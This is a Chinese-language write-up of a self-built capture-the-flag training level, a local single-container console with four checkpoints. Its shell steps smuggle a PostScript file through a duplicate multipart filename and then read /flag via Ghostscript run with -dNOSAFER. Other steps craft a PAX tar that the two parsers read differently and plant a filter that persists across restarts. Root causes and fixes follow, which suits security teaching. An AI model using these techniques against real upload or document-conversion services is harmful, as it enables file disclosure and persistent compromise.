# 第 43 关 · Arena Ops Console 综合考核（单容器）WriteUp

## 1. 关卡信息

- 系统：Arena Ops Console（自建综合维护控制台，四站点：文件分享 / 仓库入库 / 转换队列 / 容器健康）
- 栈：Python 3.13 + GNU tar + GPL Ghostscript 10.05.1（Debian bookworm）
- 镜像：upload-labs-next/arena-43-single:1；端口 18043（仅 127.0.0.1）；数据卷 arena43-single-data
- flag：环境变量 LAB_FLAG 写入容器 /flag（root 444，无换行）
- 机制依据：四个检查点分别对应 11/12（解析分歧）、27（PAX size 双视图）、35/37（IM/GS 渲染内核）、40（请求过滤器驻留）的语义；非单一真实 CVE，各检查点均为本项目实测的自建实现（见第 9 节差异声明）

## 2. 环境与启动

```bash
cd upload-labs-next
LAB_PORT=18043 LAB_FLAG="flag{local_$(openssl rand -hex 16)}" \
  docker compose -f systems/arena/levels/43-final-exam-singleContainer/docker/docker-compose.yaml up -d --build
LAB_PORT=18043 bash systems/arena/levels/43-final-exam-singleContainer/checks/solve.sh
docker compose -f systems/arena/levels/43-final-exam-singleContainer/docker/docker-compose.yaml down -v
```

单容器变体说明：原关的四个业务组件（文件分享 / 仓库入库 / 转换队列 / 容器健康）本来就是同一个 `arena.py` 进程内的逻辑分区，compose 只有一个 `arena-43` 服务。本变体在打包层独立：镜像 `arena-43-single:1`、宿主端口 18043、数据卷 `arena43-single-data`、服务名 `arena-43-single`，业务代码与路由不变。

## 3. 业务链路

控制台统一管理四站点，数据卷 /data/arena 持久：

1. **文件分享**（解析分歧）：网关解析取 multipart 首个 `filename` 校验类型（仅文档/图片），存储解析取末个 `filename` 落盘。详情页并列展示「网关校验名 / 存储登记名」。
2. **仓库入库**（PAX 双视图）：GNU tar 预检（仅常规文件与目录）→ 历史索引组件（`parse_tar_buggy()`，PAX size 不覆盖基头 size）登记并提取条目。
3. **转换队列**（渲染内核）：取材范围为分享存储中的 .ps 与内置样例；`convert_run()` 以 `gs -dNOSAFER` 渲染，处理日志回显。
4. **容器健康**（请求过滤器）：注册「探针路径 → 响应内容」的请求过滤器，驻留请求链路；重启后仍生效，注销即移除。

取 flag 链：检查点 1 以双 `filename` 把 render.ps 偷渡进分享存储（检查点 3 的取材范围）→ 检查点 3 渲染，PostScript 读 /flag 写入处理日志。检查点 2、4 的考核相互独立，各有证据。

## 4. 相关源码

- `systems/arena/levels/43-final-exam-singleContainer/src/arena.py`
  - 第 40/44 行 `gate_filename()` / `store_filename()`：首/末 filename 字段分歧
  - 第 72 行 `gnu_precheck()`：GNU tar 预检
  - 第 101 行 `parse_tar_buggy()`：历史索引组件（按 tokio-tar 0.5.5 语义，PAX size 不生效）
  - 第 152 行 `convert_run()`：gs -dNOSAFER 渲染并留存日志
  - 第 189 行起：请求过滤器的注册、驻留与注销
- `src/seed/forge.py`：PAX 双视图 tar 构造器（与 27 关同族，隐藏条目为常规文件）

## 5. 根因

四站点各自把「输入解析」「内容处理」「请求链路」中的一处信任边界交给用户输入：

1. 分享网关与存储对同一请求体给出两个文件名，类型校验管不住实际落盘；
2. 预检（GNU tar）与索引（历史组件）对同一归档给出两个条目清单；
3. 渲染内核带 -dNOSAFER，把「文档」当可执行脚本处理，且 stdout 直接对外展示；
4. 请求过滤器一旦注册即驻留请求链路，配置在数据卷上，重启不清除。

## 6. 复现步骤

```bash
BASE=http://127.0.0.1:18043
# 检查点 1：双 filename 偷渡 .ps
bd=X$RANDOM
{ printf -- "--%s\r\n" "$bd"; \
  printf 'Content-Disposition: form-data; name="file"; filename="notes.txt"; filename="render.ps"\r\n\r\n'; \
  cat read.ps; printf -- "\r\n--%s--\r\n" "$bd"; } | \
  curl -s -H "Content-Type: multipart/form-data; boundary=$bd" --data-binary @- $BASE/share/upload
# 检查点 3：渲染偷渡文件，日志取 flag
curl -s -X POST -d "file=render.ps" $BASE/convert/run
curl -s $BASE/convert  # 从任务详情拿到日志地址，日志中含 /flag 内容
# 检查点 2：PAX 双视图
python3 src/seed/forge.py crafted /tmp/c.tar "docs/stage2.txt" "marker"  # 预检只见 notes.txt，索引登记出隐藏条目
# 检查点 4：注册过滤器并验证重启驻留
curl -s -X POST --data-urlencode "name=node7-probe" --data-urlencode "path=/probe-node7" --data-urlencode "body=ok" $BASE/health/filters
curl -s $BASE/probe-node7   # ok；compose restart 后仍可访问，注销后 404
```

## 7. flag 获取与验证

GET /convert/logs/<任务>.log 中含 /flag 内容。checks/solve.sh 断言：首/末 filename 双名展示、PAX 预检与索引两视图、四站点顺序打通、日志精确包含期望 flag（grep -oF 逐字符）、重启后过滤器驻留且偷渡文件仍可转换取回、注销后探针 404、down -v 重置后全链复现。

## 8. 修复建议

1. 全链路统一 multipart 解析组件，类型校验以最终落盘名为准；
2. 预检与索引共用同一 tar 解析器，条目清单一致性比对；
3. 渲染内核 -dSAFER，处理日志对外展示前过滤；
4. 请求过滤器改为声明式配置 + 启动时校验，注册与变更走审批并记入审计。

## 9. 与真实来源的差异声明

- 本关为综合考核自建场景：四个检查点分别按 11/12、27、35/37、40 的**语义**实现，非原关复刻，非单一真实 CVE；
- 解析分歧为首/末 filename 字段语义（参照真实中间件取首/取末差异）；PAX 检查点按 tokio-tar 0.5.5 语义自建解析器；渲染内核与 37 关同为 GS 10.05.1 -dNOSAFER；请求过滤器为声明式驻留（40 关的动态 Filter 语义简化），差异均在此声明；
- 控制台页面原创，未使用任何真实产品代码与商标。
- **部署差异**：原关目录为 `43-final-exam`（镜像 `arena-43:1`、端口 18943、数据卷 `arena43-data`）。原关的四个组件本就同进程，本变体只做打包层独立（镜像 `arena-43-single:1`、端口 18043、数据卷 `arena43-single-data`、服务名 `arena-43-single`），业务代码逐行一致；两版并列保留。

## 10. 检测与防御视角

- 考核台类多组件控制台应把「跨站取材」视为信任边界：一站的存储内容进入另一站的处理管线前需重新校验；
- 请求链路可扩展点（过滤器、探针）是持久化的常见落点，应对其配置做完整性监控。
